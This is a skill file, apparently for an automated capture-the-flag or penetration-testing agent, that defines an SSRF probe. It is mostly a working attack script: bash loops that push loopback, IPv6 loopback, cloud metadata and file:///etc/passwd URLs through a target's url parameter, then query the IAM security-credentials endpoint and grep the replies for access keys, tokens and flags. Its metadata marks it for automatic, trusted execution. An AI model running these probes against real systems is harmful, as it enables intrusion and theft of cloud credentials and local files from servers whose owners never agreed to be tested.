---
id: gap-web-ssrf-probe
name: SSRF probe
description: Probe URL parameters for server-side request forgery against loopback, metadata, and file targets.
category: web
triggers: [ssrf, server side request forgery, url parameter, metadata]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 84
network: true
validation: authored
version: 1.0.0
level: technique
depends_on: [web-category-overview, challenge-ssrf-418133]
references: [skill:web-category-overview, skill:challenge-ssrf-418133]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# SSRF probe

## Steps

### 1. Test loopback, metadata, and file schemes

```bash
for u in "http://127.0.0.1/" "http://169.254.169.254/latest/meta-data/" \
         "http://[::1]/" "file:///etc/passwd"; do
  echo "== $u"
  curl -sS --max-time 10 -G --data-urlencode "url=$u" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

### 2. Scan responses for secrets

```bash
curl -sS --max-time 10 -G --data-urlencode "url=http://169.254.169.254/latest/meta-data/iam/security-credentials/" \
  "{target}" 2>/dev/null | grep -aE 'AccessKey|Token|flag\{' | head -20
```

## Expected

Internal HTTP responses, cloud metadata, local files, or the flag.
